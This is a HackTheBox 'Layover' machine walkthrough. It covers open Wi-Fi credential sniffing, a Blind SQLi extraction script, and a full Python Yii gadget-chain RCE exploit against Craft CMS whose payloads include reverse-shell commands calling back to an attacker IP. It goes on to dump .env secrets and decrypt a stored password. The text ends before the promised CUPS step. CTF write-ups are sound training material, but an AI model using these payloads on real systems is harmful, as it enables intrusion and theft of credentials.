---
layout: writeup-layout.njk
title: "HTB Season 12: Layover — Full Walkthrough"
icon: "/img/layover/layover.webp"
date: 2026-11-28
category: BOOT2ROOT
tags: ["writeups", "htb", "boot2root", "wifi-sniffing", "craft-cms", "yii-rce", "cups", "privesc"]
tldr: "Starting from RDP with contractor credentials, we enable the workstation's virtual Wi-Fi interfaces and sniff plaintext Craft CMS credentials over an unencrypted open AP. After bypassing a Blind SQLi rabbit hole, we achieve www-data RCE via a Yii Gadget Chain, decrypt an SMTP password from .env to SSH as aporter, and exploit a vulnerable CUPS service (CVE-2026-34990) to leak its local admin token and write an arbitrary sudoers rule for root."
description: "Full walkthrough of HackTheBox Layover (Medium): Open Wi-Fi credential sniffing, Craft CMS Yii Gadget Chain RCE, .env secret decryption, and CUPS IPP local privilege escalation."
---

| Field | Detail |
|---|---|
| **Author** | r3yshellz |
| **Platform / Difficulty** | HackTheBox Machine — Medium (845 xp) — Linux |
| **Machine Author** | TRX |
| **Core Techniques** | Open Wi-Fi Sniffing → Craft CMS Yii RCE (`CVE-2026-25498`) → `.env` Decryption → CUPS IPP Arbitrary Write (`CVE-2026-34990`) |


### Attack Chain Overview

```mermaid
graph LR
    A["Initial creds<br/>contractor:Contractor2026!"] --> B["RDP access<br/>root shell via sudo su"]
    B --> C["Enable Wi-Fi<br/>wlan2 / wlan3"]
    C --> D["Open SSID found<br/>HTB International WiFi"]
    D --> E["Monitor mode sniffing<br/>wlan3"]
    E --> F["Plaintext creds captured<br/>jenny:(redacted)"]
    F --> G["Craft CMS /admin login"]
    G --> H["Blind SQLi<br/>CVE-2026-31858 (rabbit hole)"]
    G --> I["Yii Gadget Chain RCE<br/>reverse shell as www-data"]
    I --> J["Read .env<br/>CRAFT_SECURITY_KEY leak"]
    J --> K["Decrypt mailRelayPassword<br/>(redacted)"]
    K --> L["SSH as aporter<br/>user.txt"]
    L --> M["CUPS IPP token leak<br/>CVE-2026-34990"]
    M --> N["Arbitrary write to sudoers.d<br/>root.txt 🏁"]
```
### <svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 6h16M4 12h12M4 18h16"/></svg> Simple Explanation

Picture an airport with a contractor workstation that's still "connected" to the outside world through an aircraft Wi-Fi network nobody bothered to lock. Anyone eavesdropping can read any password that floats through the air. That stolen password opens the door to the airport site's admin panel, which turns out to have a flaw in its "automatic form-printing machine" — it can be told to run any command, not just display data. Once inside, we find a vault key (an encryption key) just sitting in a config file, which we use to unlock another password that turns out to be an SSH key. At this point the system still looks fine — until we meet the "print shop clerk" (CUPS), who's way too easy to trick into handing a VIP access card to a total stranger, and from there we tell it to write a "magic letter" that makes us the highest-level admin: root.

---

## 1. Challenge Description

Machine Information

As is common in real life pentests, you will start the Layover box with credentials for the following account contractor / Contractor2026!

**Initial access info:**

| Component | Detail |
|---|---|
| Target | `10.129.247.82` (Layover, HTB) |
| Initial access | `contractor` / `Contractor2026!` |
| Note | No challenge files were provided — just the credentials above, typical of a real-world pentest simulation |

## 2. Concepts You Need to Understand

- **Open Wireless Network Sniffing:** A Wi-Fi network without encryption (no WPA2/WPA3) means all the traffic flowing through it can be read by anyone within signal range. The analogy: talking through a megaphone in an open field — anyone nearby can hear the conversation, including a password "shouted" through a plaintext HTTP request.
- **Blind SQL Injection (Boolean-based):** A technique for stealing database data without seeing the query result directly — all you get back is a "True/False" answer, which you use to reconstruct the data character by character, like a game of 20 questions played thousands of times in a row.
- **Yii Gadget Chain Deserialization RCE:** Craft CMS is built on top of the Yii framework, which allows part of an object's configuration to be built from user input (`as <behavior>`). If validation isn't strict enough, an attacker can "smuggle in" the `AttributeTypecastBehavior` class plus a wildcard event listener (`on *`) so that whenever any event fires, the server is forced to run a system command — like slipping a letter to a mail clerk that secretly contains an order, and the clerk carries it out without question.
- **Secrets-in-.env / Encryption Key Exposure:** Many applications store a `SECURITY_KEY` in a `.env` file to encrypt sensitive data in the database. The problem: once an attacker can read the server's filesystem (via RCE), that key gets read too — so the encryption in the database becomes pointless, because the lock and the key are kept in the same drawer.
- **CUPS IPP Admin Token Leak & Arbitrary File Write (CVE-2026-34990):** The CUPS printing service, running as root, can be lured into creating a new printer that points to an attacker-controlled fake listener. When CUPS tries to "say hi" to that printer, it ends up leaking its local admin token. That token is then used to tell CUPS to "print" a document to any filesystem location — including `/etc/sudoers.d/` — with root privileges.

## 3. Reconstructing the Thought Process (Recon & Analysis)

**What I saw first:** Given the credential `contractor / Contractor2026!` right from the start, and the nmap results only showed 2 open ports: SSH (22) and RDP (3389).

**Initial hypothesis:** Since SSH likely needs a different credential or key, RDP is the main way in with the credential we already have — and once inside, there's probably something on this workstation that leads to another network (given the "Layover"/airport theme).

**Why this hypothesis makes sense:** The challenge name and the "contractor in an airside environment" scenario usually come with a workstation connected to an extra operational network beyond the normal office network — so there's likely an additional network interface that needs to be enabled first.

#### Step 1 — RECONNAISSANCE
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out the network layout on the target

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ sudo nmap -sCV <TARGET-IP>
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-28 10:51 +0000
Nmap scan report for 10.129.247.82 (10.129.247.82)
Host is up (0.23s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
3389/tcp open  ms-wbt-server Microsoft Terminal Service
Service Info: OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.11 seconds

```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
Two open ports here: SSH 22 and 3389 ms-wbt-server
- Port 22 SSH isn't accessible right now, since we don't have the credential it needs — trying it now would just fail with the current credential. Maybe later on, after a few more stages, we'll find a way in.
- Port 3389 RDP makes sense to access since we were given an initial credential, and sure enough, it works.

#### Step 2 — Enumeration on RDP Access
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find a vulnerability we can escalate later

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ xfreerdp /v:<TARGET-IP> /u:contractor /p:Contractor2026!
```
- To get the RDP view
```bash
sudo su
```
- We can access this terminal as root using the credential we have!
```bash
ip a
```
- The goal is to see what networks this terminal is connected to

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
6: wlan2: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default qlen 1000
    link/ether 02:00:00:00:02:00 brd ff:ff:ff:ff:ff:ff
7: wlan3: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default qlen 1000
    link/ether 02:00:00:00:03:00 brd ff:ff:ff:ff:ff:ff
10: eth0@if11: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether 00:16:3e:83:ea:41 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 10.159.143.45/24 metric 100 brd 10.159.143.255 scope global dynamic eth0
       valid_lft 3191sec preferred_lft 3191sec
    inet6 fd42:3ff5:6554:20e5:216:3eff:fe83:ea41/64 scope global mngtmpaddr noprefixroute 
       valid_lft forever preferred_lft forever
    inet6 fe80::216:3eff:fe83:ea41/64 scope link 
       valid_lft forever preferred_lft forever
```
- We found one internal NAT network (eth0) and two virtual Wi-Fi interfaces, wlan2 and wlan3, both in DOWN state

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
In an airport (airside) environment, workstations often have a physical/virtual Wi-Fi card to connect to the airport's or an aircraft's operational network. We need to bring it up to see what's out there "in the air."

#### Step 3 — Wi-Fi Enumeration & Association
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Enable the Wi-Fi network to get the context and data we need

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
ip link set wlan2 up
```
```bash
iw dev wlan2 scan
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
BSS 02:00:00:00:00:00(on wlan2)
	last seen: 3068.881s [boottime]
	TSF: 1795865117438888 usec (20785d, 11:25:17)
	freq: 2437.0
	beacon interval: 100 TUs
	capability: ESS ShortSlotTime (0x0401)
	signal: -30.00 dBm
	last seen: 0 ms ago
	Information elements from Probe Response frame:
	SSID: HTB International WiFi
	Supported rates: 1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 
	DS Parameter set: channel 6
	ERP: Barker_Preamble_Mode
	Extended supported rates: 24.0 36.0 48.0 54.0 
	Supported operating classes:
		 * current operating class: 81
	Extended capabilities:
		 * Extended Channel Switching
		 * Multiple BSSID
		 * SSID List
		 * Operating Mode Notification
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
wlan2 detects the SSID "HTB International WiFi" with a very strong signal (-30 dBm) and OPEN with no Privacy tag (no WPA/WPA2 encryption). This is an Open Network Vulnerability. We connect to this network to get a route to the internal server. After enabling Wi-Fi, we can also see a website open in Chromium on the RDP session, where we find the endpoint http://portal.international.htb/miles/, which might be useful in the next stage!

#### Step 4 — Website Enumeration
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find out what we can do on the website, and hopefully find a flaw

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
- At first, when we access it, we only see a static website with no user input whatsoever for the HTB International Airport Portal
- Tried common credentials on the "miles" login menu, and the result when using admin:admin

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
- But even with admin access, the result is unsatisfying — no escalation path — so I figured this part of the website is a dead end

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
The website dead end proves we need to take another route, and we now know the Wi-Fi network has no encryption, which makes things easier if we can capture plaintext credentials flowing through the network!

#### Step 5 — Internal Recon & Sniffing
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Prove that we can capture the credential needed for escalation

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ ip link set wlan3 down
$ iw dev wlan3 set type monitor
$ ip link set wlan3 up
$ iw dev wlan3 set channel 6
$ tshark -i wlan3 -a duration:120 -Y 'http.request.method=="POST"' -T fields -e ip.src -e http.request.full_uri -e urlencoded-form.key -e urlencoded-form.value
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
Running as user "root" and group "root". This could be dangerous.
Capturing on 'wlan3'
10.13.37.132	http://portal.international.htb/miles/login.php	username,password	jenny,<redacted>
1 packet captured
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
Yep, the result is exactly what we predicted — we can capture a plaintext credential, so we moved on to network sniffing. Since wlan3 is on the same channel as the Access Point, we switched it to Monitor Mode (capturing every packet in the air, not just packets addressed to our own MAC address).
As a result, we captured a plaintext HTTP POST request from user jenny with password <redacted>. This is a fatal weakness: unencrypted credential transmission (HTTP over Open Wi-Fi).

## 4. Exploitation / Solution

#### Step 6 — Web Exploitation (Craft CMS Exploitation)
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Escalate now that we have a new /admin login panel endpoint

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
- Yep, totally by accident, and as is typical in pentesting, we tried something common for enumeration on http://portal.international.htb/, manually enumerating directories, and found the login panel endpoint /admin
- If you enter the credential we have, jenny:<redacted>, we can access the Craft CMS dashboard panel
- At first I found that the version shown on the UI was Craft CMS 5.9.8, and I found a report about a Blind SQLi, CVE-2026-31858
```bash
$ curl -i -s -b jar.txt -x socks5h://127.0.0.1:9050 \
  -X POST "http://portal.international.htb/index.php?p=admin/actions/element-search/search" \
  -H "X-CSRF-Token: Wkntj-WUAhXW7o0kn2CR3RZ3ea1YA1EdOCJ5R0CeykPGOWTWJZXunJFX8Bd7hYkhEUQfjQ6PDIcMsfMe4FX3lqTkuO_sZgMjGxiP1cNVDfTwA743S_hqLUCIn9vYgUSPtPNpJZB4lF210_ZcIUS2TMgO1yKQ563Q5CMjGjiaW-Not2k_MiA72tCVVqpVaLSfOhYPEjy6-KjlTn6BtuZJ-RTIjCENLc8icj0uTBEOEgHRrwuXdCWjRvKU2u00wSRPt7gUKCYn6TftP7Q1hJIvgzeVoJPRjtqIUGdAKyi95PtkaZCRZo5RLcEPTnWwrr2-snXuhcFaEqhAomyGm4MLVgnHAKNZj0n9gdmJtRRZTlrgKo9bw1pIZ2F0v5jEG-sgC9PlfGo9" \
  -H "Content-Type: application/json" \
  -H "Accept: application/json" \
  -d '{"search":"","criteria":{"orderBy":"id"}}'
```
- PoC to prove the Blind SQLi exists in this version

> Blind SQLi Exploitation, I used this Python script format for the SQLi
Step 1 is to know the architecture for the db
```python
#!/usr/bin/env python3
import subprocess

URL   = "http://portal.international.htb/index.php?p=admin/actions/element-search/search"
TOKEN = "Wkntj-WUAhXW7o0kn2CR3RZ3ea1YA1EdOCJ5R0CeykPGOWTWJZXunJFX8Bd7hYkhEUQfjQ6PDIcMsfMe4FX3lqTkuO_sZgMjGxiP1cNVDfTwA743S_hqLUCIn9vYgUSPtPNpJZB4lF210_ZcIUS2TMgO1yKQ563Q5CMjGjiaW-Not2k_MiA72tCVVqpVaLSfOhYPEjy6-KjlTn6BtuZJ-RTIjCENLc8icj0uTBEOEgHRrwuXdCWjRvKU2u00wSRPt7gUKCYn6TftP7Q1hJIvgzeVoJPRjtqIUGdAKyi95PtkaZCRZo5RLcEPTnWwrr2-snXuhcFaEqhAomyGm4MLVgnHAKNZj0n9gdmJtRRZTlrgKo9bw1pIZ2F0v5jEG-sgC9PlfGo9"
JAR   = "jar.txt"
CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789$./_-@!{}"

def request(where):
    r = subprocess.run(
        ["curl","-s","-w","\n@@@%{http_code}",
         "-b",JAR,"-x","socks5h://127.0.0.1:9050",
         "-X","POST",URL,
         "-H",f"X-CSRF-Token: {TOKEN}","-H","Accept: application/json",
         "--data-urlencode","elementType=craft\\elements\\User",
         "--data-urlencode","siteId=1",
         "--data-urlencode","search=",
         "--data-urlencode",f"criteria[where]={where}"],
        capture_output=True, text=True)
    body, _, code = r.stdout.rpartition("@@@")
    return code.strip(), body

def true(cond):
    code, body = request(f"1=1 AND ({cond})")
    if code == "500":
        raise RuntimeError("SQL error on condition: " + cond)
    return '"elements":[{' in body

def extract(expr, maxlen=200):
    out = ""
    for i in range(1, maxlen+1):
        for c in CHARS:
            if true(f"ASCII(SUBSTRING(({expr}),{i},1))={ord(c)}"):
                out += c
                print("\r[+] " + out, end="", flush=True)
                break
        else:
            break
    print()
    return out

print("[*] sanity 1=1 ->", true("1=1"))   # should be True
print("[*] sanity 1=2 ->", true("1=2"))   # should be False

print("[ver]        ", extract("SELECT VERSION()", 15))
print("[db]         ", extract("SELECT database()", 30))
print("[tables]     ", extract("SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()", 400))
print("[user_tbl]   ", extract("SELECT table_name FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%user%' LIMIT 1", 40))
```
> Step 2 Search for important table
add this line code
```python
print("[*] Finding user-related tables...")
print("[user_tbl1] ", extract(
    "SELECT table_name FROM information_schema.tables "
    "WHERE table_schema=database() "
    "AND table_name LIKE '%users%' "
    "LIMIT 1",
    100
))

print("[user_tbl2] ", extract(
    "SELECT table_name FROM information_schema.tables "
    "WHERE table_schema=database() "
    "AND table_name LIKE '%user%' "
    "LIMIT 1 OFFSET 1",
    100
))

print("[entry_tbl] ", extract(
    "SELECT table_name FROM information_schema.tables "
    "WHERE table_schema=database() "
    "AND table_name LIKE '%elements%' "
    "LIMIT 1",
    100
))
```
> Step 3 find an interesting users
```python
print("[users] ", extract(
    "SELECT GROUP_CONCAT(username) FROM users",
    300
))
```
> Step 4 find the column of the table
```python
for n in range(1, 16):
    print(f"[col{n+1}] ", extract(
        f"SELECT column_name FROM information_schema.columns "
        f"WHERE table_schema=database() "
        f"AND table_name='users' "
        f"ORDER BY ordinal_position LIMIT 1 OFFSET {n}",
        100
    ))
```
> Step 5 extract the password hash
```python
print("[admin_hash] ", extract(
    "SELECT password FROM users "
    "WHERE username='admin' LIMIT 1",
    200
))
```

> Trying Remote Code Execution (RCE) via Yii Gadget Chain
using this Python script
```python
import requests, re

base = 'http://portal.international.htb'
s = requests.Session()
s.headers.update({'User-Agent': 'Mozilla/5.0'})

r = s.get(base + '/admin/login', timeout=10)

csrf = re.search(
    r'name="CRAFT_CSRF_TOKEN" value="([^"]+)"',
    r.text.replace('\\"', '"')
).group(1)

s.post(
    base + '/index.php?p=admin/actions/users/login',
    json={
        'CRAFT_CSRF_TOKEN': csrf,
        'loginName': 'jenny',
        'password': '<redacted>'
    },
    headers={
        'X-CSRF-Token': csrf,
        'X-Requested-With': 'XMLHttpRequest',
        'Accept': 'application/json'
    },
    timeout=10
)

r2 = s.get(base + '/admin/dashboard', timeout=10)

csrf2 = re.search(
    r'csrfTokenValue":"([^"]+)"',
    r2.text
).group(1)

for cmd in [
    'bash -c "bash -i >& /dev/tcp/10.13.37.182/4444 0>&1"',
    'busybox nc 10.13.37.182 4444 -e /bin/bash',
    'ncat 10.13.37.182 4444 -e /bin/bash'
]:
    payload = {
        "elementType": "craft\\elements\\Category",
        "siteId": 1,
        "search": "",
        "condition": {
            "class": "craft\\elements\\conditions\\ElementCondition",
            "elementType": "craft\\elements\\Category",
            "fieldLayouts": [
                {
                    "as rce": {
                        "__class": "yii\\behaviors\\AttributeTypecastBehavior",
                        "__construct()": [
                            {
                                "attributeTypes": {
                                    "typecastBeforeSave": [
                                        "Psy\\Readline\\Hoa\\ConsoleProcessus",
                                        "execute"
                                    ]
                                },
                                "typecastBeforeSave": cmd
                            }
                        ]
                    },
                    "on *": "self::beforeSave"
                }
            ]
        },
        "CRAFT_CSRF_TOKEN": csrf2
    }

    try:
        pr = s.post(
            base + '/index.php?p=admin/actions/element-search/search',
            json=payload,
            headers={
                'X-CSRF-Token': csrf2,
                'X-Requested-With': 'XMLHttpRequest',
                'Accept': 'application/json'
            },
            timeout=8
        )

        print(cmd, pr.status_code)

    except Exception as e:
        print(
            cmd,
            'timeout (shell probably already popped)',
            type(e).__name__
        )
```
- Activate your listener in second terminal tab
- And execute python3 rce.py

> Post-Exploitation
Shell stabilization
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
CTRL+Z
stty raw -echo; fg + Enter twice
```
- This step to get a better reverse shell for execution

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
HTTP/1.1 500 Internal Server Error
Server: nginx/1.24.0 (Ubuntu)
Date: Sun, 27 Sep 2026 00:26:19 GMT
Content-Type: application/json; charset=UTF-8
Transfer-Encoding: chunked
Connection: keep-alive
Expires: 0
Pragma: no-cache
Cache-Control: no-cache, no-store, must-revalidate
X-Robots-Tag: none
Content-Security-Policy: frame-ancestors 'self'
X-Frame-Options: SAMEORIGIN
X-Content-Type-Options: nosniff
X-Powered-By: Craft CMS
Set-Cookie: 2cb1a3a14fcd5ae47f13ce1f16eb0d41_identity=4945f1cd4a1c1cc93ba8cf446a0510d6136397941d9bc5f2c52cc7100084b4e7a%3A2%3A%7Bi%3A0%3Bs%3A41%3A%222cb1a3a14fcd5ae47f13ce1f16eb0d41_identity%22%3Bi%3A1%3Bs%3A159%3A%22%5B2%2C%22%5B%5C%223ncxTfmA_pwX08ivXfWwWAkHb2zq-XiIcEED0FJlDAjvcMbeXzIlWazP4l9t1ZDVd6zBOc_JpvyzXN7pHqlNsQj3e_6BpIXpK8D1%5C%22%2Cnull%2C%5C%22ca5a5863fb6041f5b03dd828f8c63641%5C%22%5D%22%2C3600%5D%22%3B%7D; expires=Sun, 27 Sep 2026 01:26:19 GMT; Max-Age=3600; path=/; HttpOnly

{"name":"Exception","message":"A server error occurred.","code":0} 
```
- Whoa, this is real proof our SQLi is landing in the Craft CMS process

> Blind SQLi process
```text
Step 1
sanity 1=1 -> True
sanity 1=2 -> False
[ver]       10.11.14-MariaD
[db]        craft
[tables]    searchindexqueue_fields
[user_tbl]  userpermissions_users

Step 2
we found users table
userpermissions_users
users
elements_owners

Step 3
[*] sanity 1=1 -> True
[*] sanity 1=2 -> False
[*] Finding user-related tables...
[+] admin
[users]  admin
we found admin!

Step 4
searching for 1 - 16 column
and we found an intresting part of the column!
users
├── id
├── photoId
├── affiliatedSiteId
├── active
├── pending
├── locked
├── suspended
├── admin
├── username     ← important
├── fullName
├── firstName
├── lastName
├── email
├── password     ← TARGET
└── lastLoginDate

Step 5
[*] sanity 1=1 -> True 
[*] sanity 1=2 -> False 
[*] Finding user-related tables... 
[+] $2y$13$ZdTZwteklJx2.z6sEY35pehuiOsB28y3sGJTNozu.xTpYRe4MCGg2 
[admin_hash] $2y$13$ZdTZwteklJx2.z6sEY35pehuiOsB28y3sGJTNozu.xTpYRe4MCGg2

Trying to cracked is a rabbit hole, so we must find another vulnerable factor, to escalate the craft cms access
```

> Got shell as www-data after exploitation
```text
contractor@airside-ws01:~$ nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.13.37.10 41010
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
whoami
www-data
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
At first I thought this Blind SQLi was the way in, and after trying to crack the fully extracted password hash it turned out to be a rabbit hole, not worth it. But I found a new vulnerability factor that leads to RCE, since Craft CMS is built on top of the Yii framework. This version is vulnerable to Deserialization / SSTI via a Gadget Chain in the search feature.
The PoC I did was using a Python script that crafts the JSON payload with the class yii\behaviors\AttributeTypecastBehavior to execute a bash command and pop a reverse shell.

#### Step 7 — Configuration Dumping, Decryption, and Lateral Movement
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Enumerate the shell we got and look for the next escalation stage

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
cat /var/www/portal/.env
ls /home
```
- Checking the standard config file and the /home folder to find out the victim user

```bash
cd /var/www/portal/
php -r '
define("CRAFT_BASE_PATH", "/var/www/portal");
require "vendor/autoload.php";
$dotenv = Dotenv\Dotenv::createImmutable("/var/www/portal"); 
$dotenv->safeLoad();
$app = require "vendor/craftcms/cms/bootstrap/console.php";
foreach ($app->getDb()->createCommand("SELECT * FROM htbairways_settings")->queryAll() as $r) print_r($r);
'
```
- This command is used to run PHP directly from the terminal to read the database config from the htbairways_settings table in the Craft CMS database.

```bash
php -r '
define("CRAFT_BASE_PATH", "/var/www/portal");
require "vendor/autoload.php";
$app = require "vendor/craftcms/cms/bootstrap/console.php";
$blob = "u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=";
echo $app->getSecurity()->decryptByKey(base64_decode($blob), "<redacted>") . "\n";
'
```
- We can see that mailRelayPassword isn't stored as plaintext, but as ciphertext (Base64). Craft CMS uses AES-256-CBC encryption keyed with the CRAFT_SECURITY_KEY we found in the .env file

```bash
ssh aporter@10.13.37.10
```
- Accessing SSH after getting the credential


**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
# Read about configuration, here:
# https://craftcms.com/docs/5.x/configure.html

# The application ID used to to uniquely store session and cache data, mutex locks, and more
CRAFT_APP_ID=CraftCMS--41606de1-cf7a-4fc5-8b1e-6f746d801adf

# The environment Craft is currently running in (dev, staging, production, etc.)
CRAFT_ENVIRONMENT=production

# General settings
CRAFT_SECURITY_KEY=<redacted>
CRAFT_DEV_MODE=false
CRAFT_ALLOW_ADMIN_CHANGES=false
CRAFT_DISALLOW_ROBOTS=true

CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=<redacted>
CRAFT_DB_TABLE_PREFIX=

PRIMARY_SITE_URL=http://portal.international.htb/
CRAFT_ENABLE_TWIG_SANDBOX=true

aporter
```
- Here we found a bunch of important credentials like CRAFT_SECURITY_KEY and CRAFT_DB_PASSWORD, and we also learned the victim user: aporter

```text
Array
(
    [id] => 1
    [name] => mailRelayPassword
    [value] => u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=
    [dateCreated] => 2026-07-16 03:19:52
    [dateUpdated] => 2026-07-16 03:19:52
)
```
- Found a hardcoded secrets disclosure. Per OWASP standards, web applications often store API, SMTP, or third-party service configuration inside the database. We found a setting for mailRelayUser (aporter) and an encrypted mailRelayPassword.

```text
Result for Decryption : <redacted>
```
- Bypassing cryptography complexity: if we tried to decrypt this manually with Python, we'd have to guess the cipher mode, extract the Initialization Vector (IV), and handle PKCS7 padding. By calling the app's native function $app->getSecurity()->decryptByKey(), we let the application do it for us. This saves time and is 100% accurate.
